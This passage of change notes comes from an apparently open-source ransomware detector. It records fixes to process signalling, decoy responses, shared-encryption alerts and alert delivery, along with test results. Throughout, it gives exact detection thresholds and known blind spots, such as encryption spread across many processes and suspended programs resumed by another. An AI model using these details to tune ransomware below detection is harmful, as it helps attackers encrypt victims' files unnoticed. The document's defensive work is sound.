also fall back to signalling the entire macOS process group when the
identity interface was unavailable.

Apple's [process identity checks](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c#L3028-L3052)
distinguish a process lifetime from the version associated with its
executable. The [libproc signal wrapper](https://github.com/apple-oss-distributions/xnu/blob/main/libsyscall/wrappers/libproc/libproc.c#L2925-L2938)
reports failure to the caller. Each retry keeps the original lifetime
and uses a freshly checked version. At most three signal requests per
helper per stop. No retry after an unchanged version, loss of identity
or reuse. Persistent refusals remain tracked and warn without process
arguments or raw diagnostics. A failed request does not prevent
visiting the remaining verified helpers. The worker itself still stops
when the macOS helper interface is unavailable.

An initial implementation accessed its identity map too early. The
first wider run had 18 constructor errors and two missing-tracker or
cleanup assertions. After correcting initialisation, 74 passed and
five skipped. Two further tests exposed a non-OS backend exception
and a missing fallback warning. The final tests use a simulated table
for the race, and only test-owned children for the macOS integration.
They do not prove cleanup of descendants missed before discovery or
under continuous program changes.

**S-Y1 and S-Y4 decision.** The 20 inert administrator examples had
identical scores, contribution lists and scan status at `e46ae74` and
`f9eccc7`. Retain 40 for the application log reset, 65 for the backup
service-stop example and 65 for the encryptor-shaped backup strings.
The observable evidence is shared with the corresponding attack
imitations. Keep the current rules pending stronger evidence. No
change to the signed rule policy or alert threshold.

The focused run of `test_helper_retry.py`, `test_helper_processes_libproc.py`,
`test_escaped_helpers.py`, `test_worker_limits.py` and `test_workers.py`
passed 98 tests with eight skipped and the runaway allocation test
explicitly deselected. The macOS test stopped its two observed helpers
while its independent child remained alive.

At `f6866fe`, the offline comparison with the preceding code on 7,681
paths and 284 additional paths showed no result changes (18 and zero
alarms). All four probe groups and `cases_review` matched, including
515 of 539 attack imitations, 3 of 327 ordinary imitations and 16 of
16 review cases at Medium or above. Timings are excluded.

Verification on `f6866fe` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,498 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

### CR-79. Unidentified bursts

Six of eight new tests failed on the CR-78 checkpoint. Ten observed,
encrypted-looking changes produced no alert, even with a delayed poll.
A simulated direct stop also reached containment with PID zero.
The main best-effort source now hands unresolved changes to a separate,
bounded history after the two-second attribution period. It counts
distinct paths using the original change times and existing file and
note thresholds. The parallel SMB observer does not repeat the alert.
The change remains available for later attribution.

This warning cannot call the stopper, run configured response actions,
inspect a process or discard recovery copies. Both mail and webhook
identify the uncertainty. Unrelated jobs can contribute to a burst.
Files that change again before observation or never generate a file
event can still be missed.

The focused run covered unknown writers, writer attribution, runtime
guard and source edges, remote sessions and outbox hardening. It passed
148 tests, skipped two and deselected four with
`-k 'not simulator and not live'`. A first command named absent mail
and outbox test files and collected no tests. The corrected run used
the existing outbox hardening module and exercised mail composition
in the new tests.

The full safe run at `21b5de8` exposed two test issues. The focused
filter above also excluded a test with "delivery" in its name. Its
clock lacked `perf_counter`, so the simulated lookup could not run.
The other failure saw only two ordinary children alive, below the
minimum of three. The log showed later children had exited. It did
not establish why those individual children ended. A controlled slow
inspection reproduced the shared lifetime problem (one of five
inspected). The fixture tool now starts, warms up, checks and reaps
one child at a time. All five controlled inspections run, without
changing the real test's minimum or its assertions about findings.
The corrected clock and both fileless checks passed with the earlier
modules under `-k 'not simulator'` (152 passed, two skipped, two
deselected). The scanner comparison at `21b5de8` was unchanged.

At `c972fe9`, the offline comparison with the preceding code on 7,681
paths and 284 additional paths showed no result changes (18 and zero
alarms). All four probe groups and `cases_review` matched, including
515 of 539 attack imitations, 3 of 327 ordinary imitations and 16 of
16 review cases at Medium or above. Timings are excluded.

Verification on `c972fe9` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,507 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

### CR-80. Stop only the identified writable holder of a changed decoy

The first 22 simulated checks failed. The expanded set failed 29
checks before repair. One example selected a writer, a neighbouring
editor and a child. Windows included a reader. Another test reproduced
a missing access mode inheriting the previous process's permission in
the macOS listing. A later simulation changed the file during the
second lookup. Rechecking the file identity after the lookup closed
that gap. Three version checks failed before requiring the same
program version in macOS decoy stops.

Hash, header and file identity now come from one open handle. The
response requires a unique writable holder of a verified, changed,
single-link regular file, checked again after pinning the process.
Linux uses a [process descriptor](https://docs.python.org/3/library/os.html#os.pidfd_open)
and [descriptor-based signalling](https://docs.python.org/3/library/signal.html#signal.pidfd_send_signal).
macOS uses the version-bound token in CR-78. No child inherits the
decision. The Windows holder lookup supplies no proof of writing and
this action only reports there. Other configured actions and the
separate runtime writer tracker are unaffected. The private file
identity stays out of the report and the script payload.

The focused run passed 133 tests and deselected 16 across decoy
writers, containment, canaries and helper signalling. One integration
check used only two test-owned children in a private directory. The
writer was suspended and resumed. The neighbouring writer kept
running. Simulated failures used no OS signals. A writable handle
cannot prove which program wrote each byte. See the threat model for
residual risks. Windows and Linux branches were simulated locally.

At `474586f`, the offline comparison with the preceding code on 7,681
paths and 284 additional paths showed no result changes (18 and zero
alarms). All four probe groups and `cases_review` matched, including
515 of 539 attack imitations, 3 of 327 ordinary imitations and 16 of
16 review cases at Medium or above. Timings are excluded.

Verification on `474586f` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,539 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

### CR-81. Incomplete memory checks

Six new warning tests failed before the change. The ordinary-process
tool also lacked a completed-read count. The first implementation
omitted a log formatting argument and caused nine failures. After
correcting it, the focused fileless run passed 85 tests, skipped one
and deselected three. Failure tests use a simulated memory reader.
They do not inspect other applications.

The scanner now records completed reads and incomplete reads by
category, warning once per category per minute. Generic errors stay
generic. It does not record raw exception text or program names in the
warning, create a finding or stop a process on a failed read. The
ordinary-process check separates a successful read with no matches
from unavailable coverage. No new privileges were requested.

At `c99b6ea`, the offline comparison with the preceding code on 7,681
paths and 284 additional paths showed no result changes (18 and zero
alarms). All four probe groups and `cases_review` matched, including
515 of 539 attack imitations, 3 of 327 ordinary imitations and 16 of
16 review cases at Medium or above. Timings are excluded.

Verification on `c99b6ea` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,545 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

### CR-82. Upload cleanup and JSON errors (SU-1 through SU-4 and RV-I1)

Four of 13 initial checks failed. On this installation a truncated form
could leave a spooled file open, and a complete first part followed by
an unfinished part reached the scanner. A simulated decoder nesting
failure escaped the intel service and its client. Disconnect,
cancellation, timeout and successful upload controls closed their
spools with the installed parser. The new code also owns cleanup for
earlier parser versions and requires the final multipart boundary.
It uses Starlette's parser spool list, an internal dependency covered
by tests. JSON decoder recursion becomes a 422 response or an intel
client error. Checks for authorization, upload size, time and slots
remain. The focused run of API, intel and local example overlay checks
passed 171 with the three socket tests deselected.

- SU-1. A trailing space, tab or line break in a process environment
  credential already fails at startup. Files deliberately trim
  surrounding whitespace. Keep the startup refusal.
- SU-3. A shared source has a shared limit. Client-controlled addresses
  cannot restore a missing source address. The example already uses
  [local traffic policy](https://kubernetes.io/docs/tutorials/services/source-ip/).
  The address and bucket controls used simulated peers. No new
  cluster trial was performed.
- RV-I1. CR-22 already invalidates capabilities after failed contact
  and refreshes them after 300 seconds. A fake clock and changed
  model verified refresh at the boundary. Changes inside that interval
  may be stale. No new cache setting was introduced.

At `fad1ba1`, the offline comparison with the preceding code on 7,681
paths and 284 additional paths showed no result changes (18 and zero
alarms). All four probe groups and `cases_review` matched, including
515 of 539 attack imitations, 3 of 327 ordinary imitations and 16 of
16 review cases at Medium or above. Timings are excluded.

Verification on `fad1ba1` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,558 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

On the earlier push `2af1689`, the GitHub macOS 3.9 job
[161057572738](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/52087287360/job/161057572738)
was cancelled with zero steps. The job log was unavailable. The
annotations report that no hosted runner took the job after multiple
attempts and note macOS capacity constraints. This is an unrun check.

### CR-82 follow-up. Closing the API with a replacement worker in flight

Two earlier focused runs (171 and 153 passes) ended with a spare
worker retry warning after the test summary. There was no diagnostic
for the failed start. Inspection found that the isolated endpoint
test left its service open. Separately, shutdown could drain an empty
queue between a refill thread's last check and insertion. Both new
checks failed. A simulated queue retained one worker after shutdown.

The endpoint test now completes the application lifespan and checks
closure. The service uses the same short lock for closing admission
and for publishing a ready spare. A worker becoming ready after
closure is stopped outside the lock. The simulated race now leaves
zero queued workers and stops the one simulated worker once. The
focused run passed 173 with three deselected. It did not emit the
warning. The earlier failed start's exact cause was not established.

A separate simulated refusal on the first of two spare shutdown
requests left the second unvisited. The failing request is now logged
by exception type. Shutdown attempts each remaining queued worker
without relying on a liveness query or sharing process information.
This cannot guarantee that the worker whose request failed stopped.
The expanded run passed 174 with three deselected.

At `803d52a`, the offline comparison with the preceding code on 7,681
paths and 284 additional paths showed no result changes (18 and zero
alarms). All four probe groups and `cases_review` matched, including
515 of 539 attack imitations, 3 of 327 ordinary imitations and 16 of
16 review cases at Medium or above. Timings are excluded.

Verification on `803d52a` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,560 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

The earlier runner cancellation on `2af1689` was followed by a
successful second attempt of the same GitHub run. The reported
checks for that revision and `194419d` were each 16 of 16 successful
on reinspection. No manual workflow or rerun was started here.
A later focused alert run again logged a spare start warning at exit.
That message alone does not establish a missed stop or its cause.

### CR-83. Alert delivery and durable queue writes (RV-S5, RV-S6)

Eleven initial failures covered redirects, response reads, missing
channel receipts and the absence of file sync. The first HTTP stub
lacked its request reference. After correcting the stub, all five
redirect statuses reproduced false success. A local in-memory adapter
exercises real Requests dispatch, without a network call.

Only 2xx from the original receiver counts as delivery. A response
hook rejects redirects before Requests can read a body to prepare
its next request. [Streamed responses](https://requests.readthedocs.io/en/latest/user/advanced/#body-content-workflow)
are closed without reading the body, including error replies.
A disabled or permanently rejected channel earns no delivery
receipt. An explicit later enqueue can reach a re-enabled channel
without duplicating one that succeeded.

Pending files are flushed and synced before replacement. A failed file
sync kept the prior complete record. Directory sync is best effort on
POSIX, including for receipt markers. There was no power interruption
test or guarantee of persistence across all filesystems. The focused
alert, outbox, output and API checks passed 153 tests.

Three additional cases tested recovery of mixed receipts after
clearing all in-memory delivery state. All three failed on the old
implementation at `803d52a`. With the fix, each receiver got exactly
one test message across both attempts. The four focused modules
passed 151 tests, with the end-of-run warning noted in CR-82.

At `503329d`, the ordinary and imitation comparisons matched. The first
safe suite found that `test_flush_alerts_delivers_the_outbox_and_exits_4_while_any_is_left`
returned 4 after a simulated successful retry. The logged
`AttributeError` followed the test's missing response close method.
The corrected stub also checks streaming, redirect refusal and
exactly one close. The original exit codes, queue status and delivery
count assertions remain. The focused flush, output failure and
outbox checks passed 53 tests. No production code changed for this fix.

At `7764dcb`, the offline comparison with the preceding code on 7,681
paths and 284 additional paths showed no result changes (18 and zero
alarms). All four probe groups and `cases_review` matched, including
515 of 539 attack imitations, 3 of 327 ordinary imitations and 16 of
16 review cases at Medium or above. Timings are excluded.

Verification on `7764dcb` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,574 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

The `503329d` run cannot serve as a complete suite result. Three
parts finished successfully, part 1 reported the retry failure and
part 3 stopped logging at 95% without a summary. The launcher log
was empty. The interruption was not attributed to a specific cause.
The complete repeat above used the corrected test.

### CR-84. Decoy registry recovery and concurrent checks (RV-S6 and S-03)

The first ten checks failed, including a test setup missing its parent
folders. With setup corrected all ten still failed. Expanding to 13
exposed invalid paths and losing the restored list on the next read.
A delayed clean check could erase a later trip and cause two alerts
for one event. Verification and comparison now share a lock per
scanner. Delivery happens outside it. The same race now gives one
alert, and independent scanners do not share that lock. Watcher
status asks whether the thread is alive. Refresh can replace a dead
observer even if the target folders are unchanged.

Two further tests changed a deployed file and its digest in the main
registry. All three files had appeared intact, even after restart
with the other copy still available. A subsequent set exposed three
failures involving bad type metadata and added paths. Two more
checks covered an extra well-formed row and an ordinary file added to
the backup. In the latter case the old removal command removed four
test files instead of the three it deployed. All files used for
removal tests were created by those tests.

Both readers now validate the deployment format. The manager checks
existing paths and digests against memory or the second list, requires
confirmation to expand a known list and retains recovered records in
memory. Three failures with a single damaged registry led to reporting
unrecoverable lists and retaining good rows. A simulated non-regular
registry failed one more check before switching to the existing
regular-file reader. The focused run passed 58 tests.

Repeating the added-row and changed-digest tests with the backup as
the altered list exposed two failures in four checks. The backup
could authorize removal of an extra file or a rewritten one. Removal
now requires agreement on path and digest from each remaining list
and a matching file. Two of three deployed files were removed in the
changed-file case, and the extra file was kept in the other case.
The two-thread test also checks that both verifications finish.
The expanded focused run passed 61 tests.

A registry finding alone can alert but cannot trigger response actions.
The two lists are recovery copies, not authenticated storage. Neither
a loss of both records before startup nor coordinated changes to both
can be reliably distinguished from legitimate state. A separate live
manager can still remember a deployment after deliberate removal by
another instance. Verify with the removing instance or restart the
monitor in that case.

#### Other item 5 checks and limits

- S-01. The 41 DMG streaming and macOS package edge tests passed,
  including the local 7-Zip path. Existing extraction streams members
  to standard output. The inert cases produced no file outside their
  work area. This does not cover every disk image parser.
- S-04. Of 78 pins applicable on this platform for Python 3.9.13, 71
  had matching installed metadata and 30 of those required a newer
  Python. An offline, hash-checked dry run targeting scratch space
  refused `annotated-types==0.8.0`. A first dry run had instead stopped
  at the externally managed interpreter guard. Offline replacement
  resolution lacked compatible cached packages including cryptography
  and Pillow. All eight historical lock revisions checked have the
  same annotated-types pin. No install, download, change to supported versions or
  lock rewrite. A validated 3.9 lock remains blocked. The documented
  CI exception still tests available releases on 3.9.
- H-03 and OOM-H. The existing XAR table checks are not measurements
  of peak memory. Nested-container, XAR and PDF high-memory work needs
  a separate isolated environment. No runaway allocation, parser fuzzing
  or resource-exhaustion trial ran on this host.

At `ca0e218`, the offline comparison with the preceding code on 7,681
paths and 284 additional paths showed no result changes (18 and zero
alarms). All four probe groups and `cases_review` matched, including
515 of 539 attack imitations, 3 of 327 ordinary imitations and 16 of
16 review cases at Medium or above. Timings are excluded.

Verification on `ca0e218` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,602 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

### CR-85. Keep the verified helper lifetime across polls (L-E5)

Two simulated reuse cases failed after additional polls before
teardown. CR-78 protected the stop itself, but a prior poll could
already have forgotten a helper and accepted the same number again.
The expanded set failed four of five, including a missing version
used as evidence of parentage and a signal attempted with zero as
the version. The control temporarily hid the original helper.

The tracker now retains the first verified lifetime per observed
helper number for that worker, even after removing a stale entry from
the live set. A subsequent process with the same number cannot be
admitted through discovery or group cleanup. A missing version alone
cannot establish ancestry or authorize a signal. Verified original
helpers remain eligible after transient read errors. The focused
helper and worker tests passed 72, skipped three and deselected the
runaway allocation test. The new checks use simulated tables only.
This retains the three-attempt limit and the discovery limitations
of CR-78. A genuinely new helper reusing a tracked number was skipped
until CR-121.

The CR-80 second lookup also accepted a writer that had moved to a
different changed decoy. Two new simulated checks failed on Linux
and macOS. Both controls where the writer retained the original file
passed. An identity-provider exception could prevent a second verified
writer from being processed. The new check failed before isolating
that error. Both observations must concern the same verified file and
process. The combined decoy, containment, helper retry and libproc
run passed 131, skipped three and deselected one. The simulations
sent no real signals.

At `8d9f24e`, the offline comparison with the preceding code on 7,681
paths and 284 additional paths showed no result changes (18 and zero
alarms). All four probe groups and `cases_review` matched, including
515 of 539 attack imitations, 3 of 327 ordinary imitations and 16 of
16 review cases at Medium or above. Timings are excluded.

Verification on `8d9f24e` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,612 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

### CR-86. Wait for a spare that is still starting (CR-82 follow-up)

The isolated upload check sometimes ended with a retry warning. A
local timing trace showed that the replacement worker was still
waiting for readiness after the service closed. In one run its stop
request arrived 1.09 seconds after close returned. The trace alone
does not explain every earlier start failure.

Both simulations failed before this change. Shutdown returned with
an unfinished spare, and a failed start announced a retry after
shutdown. The service now counts active refills and cancels pending
readiness waits. It allows up to six seconds total for the refill
threads to finish, based on a 0.5 second readiness poll and the
existing five second worker join. A blocked start is reported and a
worker returned late is stopped. A start that never returns remains
outside that guarantee. The count does not include active scans.

A separate simulated pipe closure during cancellation failed its
control before the cancellation check was added at the point of
recording worker health. Genuine failed starts still count and retry.
The focused API, intel, worker readiness, restart, reply and deployment
checks passed 181, with three socket tests deselected. With the same
trace, the replacement stop preceded close returning and the
isolated endpoint check passed. Timing in two local runs is not a
performance guarantee.

At `f729adc`, the offline comparison with the preceding code on 7,681
paths and 284 additional paths showed no result changes (18 and zero
alarms). All four probe groups and `cases_review` matched, including
515 of 539 attack imitations, 3 of 327 ordinary imitations and 16 of
16 review cases at Medium or above. Timings are excluded.

Verification on `f729adc` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,616 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

Two more unassigned jobs affected the intermediate push `697c528`.
The [macOS 3.14 lock check](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/52158719660/job/161286362922)
and the [macOS 3.9 test job](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/52158719626/job/161286363277)
were cancelled with no job steps or available logs. The GitHub
annotations say a hosted runner was never assigned and cite limited
macOS capacity. Neither attempt ran its checks.

#### Scope of the final local run

The process and service changes leave the scanner's file scoring
policy unchanged. The local worker and decoy integrations involved
only test children. Simulated process tables cover identity changes
and refused requests. The two ordinary file lists and all probe
comparisons exclude timing. They do not measure live ransomware or
the success of real-world containment. The S-04 lockfile and H-03
and OOM-H memory limits above remain open. The last reviewed state
of the three detection tradeoffs is unchanged at 40, 65 and 65.

### CR-84 follow-up. Windows watcher path assertion

The local repeat on `3a46473` passed 6,616 tests with 60 skipped
and four deselected. The [Windows 3.12 job on the earlier registry change](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/52159797093/job/161289828099)
reported one failure. Both observers existed. The watcher had
scheduled the normalized directory, but the test expected the original
letter case. A local simulated case-folding check failed at the same
assertion. The corrected test checks both observers against the single
expected native directory key and also checks that registration is
nonrecursive. The simulation and 61 focused checks passed locally.
This is a test-only correction. The scanner is unchanged since
`f729adc`. Final hosted results are attached to the PR revision.

### CR-120. Stop every verified writer of a changed decoy (CR-80 follow-up)

Found while reviewing CR-80. The decoy response stopped a process only
when it was the single holder of the changed file. A program that forked,
or opened the decoy from two processes, was reported and left running.
On Linux and macOS the lookup counts only handles that are open for
writing, and no ordinary program writes a decoy, so two holders are two
suspects. Every such process is now checked by itself: the same file
identity twice, a process handle or audit token, owner, protected list.

| Case | Before | Now |
|---|---|---|
| Two processes hold the changed decoy for writing | neither stopped | both stopped |
| One of the two is on the exclusion list | neither stopped | the other one stopped |
| A real writer that forked (two test children on this Mac) | alert only | both suspended |

The case `mixed` of `test_ambiguous_evidence_authorizes_nothing` asked for
the former behaviour and was replaced by the first two rows. All other
cases of that test are unchanged: no start time, a changed identity, a
missing process table, a missing or linked decoy, an unknown owner.
Known limit, as before: a program that keeps a decoy open for writing can
be blamed for the change of another one. Linux was only simulated here.

### CR-121. Track a later helper with a used number (CR-85 follow-up)

CR-85 skipped a new helper whose process number had been seen before.
Numbers come round in a long folder scan, and one worker serves the whole
scan, so later helpers were neither counted against the memory limit nor
stopped with the worker. The kernel records the parent at the start of a
process. That record already proves the first helper of a number, and it
proves the next one in the same way. Ended helpers are now removed before
the search, so that they do not hide a new one for one more round.

Two simulated tests of CR-85 gave the replacement the worker's own helper
as parent, which describes a helper of this worker. They now use another
parent, as a foreign program has, and it is still refused. The new test
runs 60 helpers with one number: before, the second was not tracked; now
each is tracked and the last one is stopped. The process tables of these
tests are simulated.

### CR-128. A suspended program that another program resumes (2026-12-30)

The live protection suspends a program that writes encrypted-looking files,
because a suspension can be undone after a false alarm. It remembered the
process number and ignored every later event of it. Another program of the
same user can resume the suspended one, and the system resumes it itself
when the parent ends and the program ignores the hang-up signal (tried on
this Mac). From then on it worked without another check or alert.

Measured on this Mac with the harmless simulator, 300 throwaway files and a
companion that resumes the simulator 0.1 seconds after each stop:

| Simulator | Before | Now |
|---|---|---|
| Alone | suspended, 282 of 300 files left | suspended, 285 of 300 files left |
| With the companion | suspended once, no file left | suspended twice, then killed, 235 of 300 files left |

A program that was stopped and runs again is now judged from the start
again, unless `--resume-pid` took it off the record. What it wrote before
the stop can arrive for one second and does not count, and neither does
anything that arrives while the system reports it as suspended (read on Linux
and macOS). The second stop suspends it once more. The third one kills it,
also with `RUNTIME_GUARD_MODE=suspend`, and each alert says that another
program had resumed it. A later process with the same number starts without
this record. Before, such a process was never judged.

Known limits: what the program writes in the second after a stop is lost,
Windows does not tell here whether a program is suspended, and `fg` in a
terminal counts as another program.

The case came up in the search for the cause of two whole test runs that
ended in the middle without a message. Two tests ran the loop of a scan worker
in the test process, which then left its process group. When it ended while a
test beside it held a suspended program, macOS ended the whole group. This was
repeated in a session of its own, and the two tests now stay in their
group. The program itself runs that loop only in its workers.

### CR-132. Encryption that several processes share (2026-12-30)

The live protection counted for each process alone. Eight workers with six files
each were a documented gap, and a script that starts an encryption tool once for
each file was the same case: every process ends with one file, far below the ten
that stop one. Nobody was told.

The writes of all processes that were not stopped are now counted together as
well. Twenty distinct files that look encrypted within ten seconds, from at least
two processes, or a ransom note and three such files, raise an alert that names
the programs. Nothing is stopped, because no single process is proven to be the
encryptor. The alert comes at most once in ten seconds.

| Recorded events | Before | Now |
|---|---|---|
| 8 processes, 6 files each | nothing | alert after 20 of 48 files, 0.43 s |
| one process for each of 60 files | nothing | alert after 20 of 60 files, 1.9 s |
| four programs that save 4 such files each | nothing | nothing |

Six of eleven new tests failed before (`tests/test_shared_encryption.py`). The other
recorded events keep their result. **Not tried:** a real encryptor of this kind on Linux or Windows, where
the event source names every process. Output of `gpg`, `age` and `openssl` with
their own header counts as ordinary encryption by the user, as before.

### Review of the remaining changes (CR-78 to CR-86)

The whole difference outside tests was read. No other defect was found.
The single failure of `test_no_false_positives_on_ordinary_processes` on
Windows (Python 3.12, `04b2b39`) fits the cause that this branch already
corrects in `tools/fileless_fp_check.py`: all test programs started at
once, and a slow memory read of one let the next end before its turn.
